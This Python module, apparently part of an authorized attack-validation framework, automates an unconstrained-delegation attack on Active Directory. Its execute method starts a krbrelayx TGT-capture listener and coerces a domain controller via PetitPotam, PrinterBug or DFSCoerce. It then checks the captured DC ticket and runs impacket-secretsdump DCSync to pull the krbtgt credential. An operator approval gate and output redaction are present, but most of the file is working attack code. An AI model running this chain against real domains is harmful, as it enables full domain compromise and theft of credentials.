"""UNCONSTRAINED-DELEG validation executor -- FULL (T1c-2), listener-based.

Encodes the UNCONSTRAINED-DELEG recipe (claude-mem #66146 C5)
as a krbrelayx TGT-capture listener + coercion-trigger chain on the ADR-001
:class:`ProcessManager` chassis, followed by a synchronous DCSync:

    start krbrelayx with a controlled unconstrained service key and SPN hostname
    fire a coercion trigger at <victim_dc> -> the DC authenticates to us
    poll for a fresh ccache whose client is the coerced DC and server is its TGT
    impacket-secretsdump -k -no-pass  (DCSync with the captured DC TGT)
    stop listener

Terminal fact: ``replication_dump`` -- DCSync returned replication data
(krbtgt/domain credentials). **Non-mutating** (DCSync is a replication *read*; no
AD object is written), so there is no rollback. A timeout with no captured TGT,
or a DCSync that returns nothing, is an honest ``inconclusive``/not-proved, never
a proof.

``verified_recipe = True``: the controlled service and SPN binding, fresh DC
TGT capture, and DCSync path have live CLI proof with independent scoring.
This does not certify every target environment or IOC25 handoff pair.

Secrets rule: the captured TGT lives in a private, temporary ccache. Its
principal, service, and validity are checked before use; its path and the
DCSync output never enter the receipt. The proof token uses public identifiers.

Scoring identity (the operator-supplied proof-truth facet): UNCONSTRAINED-DELEG
keys on ``{host_id}`` for operator-supplied DCs. ``target_identity`` resolves the
(overridable) ``victim_dc`` host through ``config.host_aliases``.

The supplied service key must correspond to an unconstrained-delegation account
whose SPN matches the operator-supplied callback DNS name. The cache must pass
`klist` principal/TGT validation and secretsdump must return a complete krbtgt
record. A banner alone never proves DCSync.
"""
from __future__ import annotations

import re
from pathlib import Path
from tempfile import TemporaryDirectory
from typing import Any, Optional

from ..recommend import ParamSpec, ParamValue, values
from ..predicates import file_present_nonempty
from .. import proof
from .. import netresolve
from ._reveal_common import key_material, dump_hashes
from .base import (SecretReveal, ValidationExecutor, ExecutorContext, StepRecord, RunResult,
                   redact_argv)
from .process_manager import SubprocessProcessManager, poll_for_capture
from .coercion import COERCION_METHODS, coercion_trigger_argv, machine_account, _short_name


_DEFAULT_PRINCIPAL = re.compile(r"(?im)^Default principal:\s*(\S+)")
_TGT_PRINCIPAL = re.compile(r"(?i)\bkrbtgt/([^\s@]+)@([^\s]+)")


def _captured_ccache(ctx: ExecutorContext, run_dir: Path, sam: str,
                     domain: str) -> Optional[str]:
    """Accept a fresh, parseable cache for this exact machine and realm only.

    A private per-run directory prevents stale files from prior executions.
    `klist` validates the ccache format and names before it can reach DCSync.
    Its path and output remain runtime-only.
    """
    realm = domain.upper()
    for path in sorted(run_dir.rglob("*.ccache")):
        try:
            if path.is_symlink() or not path.resolve().is_relative_to(run_dir.resolve()):
                continue
        except OSError:
            continue
        if not file_present_nonempty(str(path)):
            continue
        valid = ctx.runner.run(["klist", "-s", "-c", str(path)],
                               env={"LC_ALL": "C"}, timeout=ctx.config.tool_timeout_s)
        if valid.returncode != 0 or valid.error or valid.timed_out:
            continue
        result = ctx.runner.run(["klist", "-c", str(path)],
                                env={"LC_ALL": "C"}, timeout=ctx.config.tool_timeout_s)
        if result.returncode != 0 or result.error or result.timed_out:
            continue
        principal = _DEFAULT_PRINCIPAL.search(result.stdout or "")
        if not principal or principal.group(1).casefold() != f"{sam}@{realm}".casefold():
            continue
        if not any(source.casefold() == realm.casefold()
                   and target.casefold() == realm.casefold()
                   for source, target in _TGT_PRINCIPAL.findall(result.stdout or "")):
            continue
        return str(path)
    return None


class UnconstrainedDelegExecutor(ValidationExecutor):
    recovers_credentials = True
    technique = "UNCONSTRAINED-DELEG"
    technique_class = "delegation"
    terminal_kind = "replication_dump"
    mutating = False
    verified_recipe = True
    recipe_ref = ("#66146 C5 UNCONSTRAINED-DELEG = start krbrelayx with a controlled "
                  "unconstrained service key and SPN callback ; coerce <victim_dc> -> capture TGT ; "
                  "secretsdump -k -no-pass DCSync (live recipe verified)")

    # ---------------------------------------------------------------- params
    def param_specs(self, ctx: ExecutorContext, finding) -> list[ParamSpec]:
        victim = finding.host or ""
        return [
            ParamSpec(
                name="victim_dc", kind="target_host",
                description="The DC to coerce; its machine-account TGT is captured "
                            "and used for DCSync. Use its hostname.",
                recommended=victim,
                rationale="The host of the aranum unconstrained-delegation finding "
                          "(#66142).",
            ),
            ParamSpec(
                name="unconstrained_host", kind="target_host",
                description="DNS callback name with an SPN on the controlled "
                            "unconstrained-delegation account; required.",
                recommended="",
                rationale="The KDC must issue a service ticket to a principal whose "
                          "key the operator controls; no lab name is assumed.",
                required=True,
            ),
            ParamSpec(
                name="listener_host", kind="target_host",
                description="Local interface IP krbrelayx binds; empty uses the "
                            "route to the configured DC. Coercion uses unconstrained_host.",
                recommended="",
                rationale="Framework-managed by default (ADR-001 Decision 2); "
                          "override for an operator-positioned listener.",
                required=False,
            ),
            ParamSpec(
                name="method", kind="free",
                description="Coercion vector (auto/petitpotam/printerbug/dfscoerce).",
                recommended="auto",
                rationale="Coercer multiplexer by default (research 3.3).",
                choices=list(COERCION_METHODS),
            ),
        ]

    def target_identity(self, ctx, finding, params: dict[str, ParamValue]) -> dict[str, Any]:
        # UNCONSTRAINED-DELEG facet keys on {host_id}: resolve the (overridable)
        # victim DC host through host_aliases so the target carries host_id.
        victim = (params["victim_dc"].value if "victim_dc" in params else None) \
            or finding.host or ""
        return ctx.config.resolve_target_identity(victim)

    def steps_preview(self, ctx, finding, params) -> list[str]:
        v = values(params)
        listener = v.get("unconstrained_host") or "<required DNS callback>"
        sam = machine_account(v["victim_dc"])
        return [
            f"start krbrelayx TGT-capture listener on {v.get('listener_host') or '<routed local IP>'} "
            "with the current account's NT hash",
            f"coerce ({v['method']}) {v['victim_dc']} -> {listener}",
            f"poll for the captured {sam or '<DC>$'}.ccache artifact",
            "secretsdump -k -no-pass  (DCSync; replication_dump, non-mutating, no rollback)",
        ]

    # ---------------------------------------------------------------- execute
    def revealed_secrets(self, artifact: dict) -> list[SecretReveal]:
        return list(artifact.get("_reveal", []))

    def execute(self, ctx: ExecutorContext, finding, params: dict[str, ParamValue]) -> dict:
        # Private recovery channel, populated before downstream proof/cleanup.
        artifact = {"_reveal": []}
        ctx._pending_reveal_artifact = artifact

        def finish_artifact(*args):
            artifact.update(self._artifact(*args))
            return artifact

        cfg = ctx.config
        v = values(params)
        victim_dc = v["victim_dc"]
        unconstrained_host = v.get("unconstrained_host") or ""
        listener_host = v.get("listener_host") or ""
        method = v.get("method") or "auto"
        sam = machine_account(victim_dc)
        out_dir = Path(ctx.output_dir)
        out_dir.mkdir(parents=True, exist_ok=True)
        where = unconstrained_host or listener_host or "<local>"

        steps: list[StepRecord] = []
        errors: list[str] = []
        gate = {"classifier": "not_required", "op": None}
        mutation = {"applied": False,
                    "rollback": {"performed": False, "method": None, "verified": False}}

        def record(name, argv, res, ok, note=""):
            steps.append(StepRecord(name=name, ok=ok, argv_display=redact_argv(argv),
                                    returncode=res.returncode if res else None, note=note))

        bind_ip = listener_host or netresolve.routed_listener_ip(cfg.dc_ip)
        if not bind_ip:
            errors.append("listener_address_unavailable")
            return finish_artifact(steps, gate, mutation, None, False, errors)
        if (not unconstrained_host or not cfg.username or not cfg.nt_hash
                or re.fullmatch(r"(?:\d{1,3}\.){3}\d{1,3}", unconstrained_host)):
            errors.append("unconstrained_service_binding_required")
            return finish_artifact(steps, gate, mutation, None, False, errors)
        nt_hash = cfg.nt_hash.split(":")[-1]
        if not re.fullmatch(r"[0-9a-fA-F]{32}", nt_hash):
            errors.append("unconstrained_service_hash_invalid")
            return finish_artifact(steps, gate, mutation, None, False, errors)

        # Gate the active coercion op (non-mutating, but it drives traffic).
        verdict = ctx.authorizer.authorize(
            "coerce", {"victim_dc": victim_dc, "unconstrained_host": where})
        if verdict == "denied":
            gate["classifier"] = "denied"
            gate["op"] = "coerce"
            errors.append("gate_denied:coerce")
            return finish_artifact(steps, gate, mutation, None, False, errors)
        if verdict == "approved":
            gate["classifier"] = "approved"
            gate["op"] = "coerce"

        with TemporaryDirectory(prefix="unconstrained-", dir=out_dir) as private_dir:
            run_dir = Path(private_dir)
            # 1) start the krbrelayx TGT-capture listener (non-blocking).
            listener_argv = ["krbrelayx", "-ip", bind_ip, "-l", str(run_dir),
                             "-f", "ccache", "-hashes",
                             "aad3b435b51404eeaad3b435b51404ee:" + nt_hash]
            try:
                handle = ctx.proc_manager.start(listener_argv, cwd=str(run_dir))
            except OSError as exc:
                record("start_listener", listener_argv, None, False, note=f"spawn failed: {exc}")
                errors.append("listener_start_failed")
                return finish_artifact(steps, gate, mutation, None, False, errors)
            if isinstance(ctx.proc_manager, SubprocessProcessManager):
                _ready_output, listener_ready = poll_for_capture(
                    ctx.proc_manager, handle,
                    success=lambda output: "Servers started, waiting for connections" in output,
                    interval_s=max(0.05, cfg.poll_interval_s),
                    timeout_s=min(5, cfg.tool_timeout_s),
                )
                if not listener_ready:
                    ctx.proc_manager.stop(handle)
                    record("start_listener", listener_argv, None, False,
                           note="listener did not become ready")
                    errors.append("listener_start_failed")
                    return finish_artifact(steps, gate, mutation, None, False, errors)
            record("start_listener", listener_argv, None, True,
                   note=f"krbrelayx on {where}")

            def capture_tgt():
                path = _captured_ccache(ctx, run_dir, sam, cfg.domain)
                for reveal in key_material(self.technique, "ccache", sam, path):
                    if reveal not in artifact["_reveal"]:
                        artifact["_reveal"].append(reveal)
                return path is not None

            # 2) fire the coercion trigger (synchronous) to make the DC authenticate.
            try:
                trig_argv = coercion_trigger_argv(method, victim_dc, unconstrained_host, cfg)
                res = ctx.runner.run(trig_argv, timeout=cfg.tool_timeout_s, cwd=str(run_dir))
                fired = (res.returncode == 0 and not res.timed_out and not res.error
                         and not re.search(r"(?im)^usage:\s*coercer coerce",
                                           (res.stdout or "") + "\n" + (res.stderr or "")))
                record("coerce_trigger", trig_argv, res, fired,
                       note=f"method={method}" + ("" if fired else " (trigger did not run)"))

                # 3) poll for the captured <DC>$.ccache ARTIFACT.
                _out, captured = poll_for_capture(
                    ctx.proc_manager, handle,
                    success=lambda _o: capture_tgt(),
                    interval_s=cfg.poll_interval_s, timeout_s=cfg.tool_timeout_s)
            finally:
                capture_tgt()
                ctx.proc_manager.stop(handle)

            ccache = _captured_ccache(ctx, run_dir, sam, cfg.domain)
            capture_tgt()
            captured = captured or (ccache is not None)
            # Step note never carries the ccache path (it is secret-marked).
            record("tgt_capture", listener_argv, RunResult(returncode=None), captured,
                   note=f"captured {sam} TGT" if captured else "no TGT captured")
            if not captured or ccache is None:
                errors.append("unconstrained_no_tgt")
                return finish_artifact(steps, gate, mutation, None, False, errors)
            if not fired:
                errors.append("coercion_trigger_failed")
                return finish_artifact(steps, gate, mutation, None, False, errors)

            # 4) DCSync with the captured DC TGT (secretsdump -k -no-pass). ------
            # Presence-only: we test whether replication data came back, never store it.
            dcsync_argv = ["impacket-secretsdump", "-k", "-no-pass", "-dc-ip", cfg.dc_ip,
                           f"{cfg.domain}/{sam}@{victim_dc}"]
            res = ctx.runner.run(dcsync_argv, timeout=cfg.tool_timeout_s,
                                 env={"KRB5CCNAME": ccache}, cwd=str(run_dir))
            hashes = dump_hashes(self.technique, (res.stdout or "") + "\n" + (res.stderr or ""))
            if not any(r.principal.replace("/", "\\").rsplit("\\", 1)[-1]
                       .casefold() == "krbtgt" for r in hashes):
                # Hardened DCs can reject a full DRSUAPI dump through SPN
                # target-name validation while still permitting the scoped
                # krbtgt replication proof. Keep one public dcsync step and
                # never expose either command's returned credential material.
                dcsync_argv = [
                    "impacket-secretsdump", "-k", "-no-pass",
                    "-just-dc-user", "krbtgt", "-dc-ip", cfg.dc_ip,
                    f"{cfg.domain}/{sam}@{victim_dc}",
                ]
                res = ctx.runner.run(dcsync_argv, timeout=cfg.tool_timeout_s,
                                     env={"KRB5CCNAME": ccache}, cwd=str(run_dir))
                hashes = dump_hashes(
                    self.technique, (res.stdout or "") + "\n" + (res.stderr or ""),
                )
            artifact["_reveal"].extend(hashes)
            dcsync_ok = bool(res.returncode == 0 and not res.error and not res.timed_out
                             and any(r.principal.replace("/", "\\").rsplit("\\", 1)[-1]
                                     .casefold() == "krbtgt"
                                     for r in hashes))
            record("dcsync", dcsync_argv, res, dcsync_ok,
                   note="replication data returned" if dcsync_ok else "no replication data")
            if not dcsync_ok:
                errors.append("dcsync_failed")
                return finish_artifact(steps, gate, mutation, None, False, errors)

            terminal_fact = proof.build_terminal_fact(
                self.terminal_kind, ok=True,
                predicate=(f"captured {sam}'s TGT via unconstrained delegation and used it "
                           "for DCSync (krbtgt/replication data returned)"),
                proof_token=proof.proof_token("UNCONSTRAINED-DELEG", cfg.domain, victim_dc,
                                              sam, "dcsync_krbtgt"),
                extra={"victim": sam, "method": method})
            return finish_artifact(steps, gate, mutation, terminal_fact, True, errors)

    @staticmethod
    def _artifact(steps, gate, mutation, terminal_fact, complete, errors) -> dict:
        return {"steps": [s.as_step() for s in steps], "gate": gate,
                "mutation": mutation, "terminal_fact": terminal_fact,
                "complete": complete, "errors": errors}
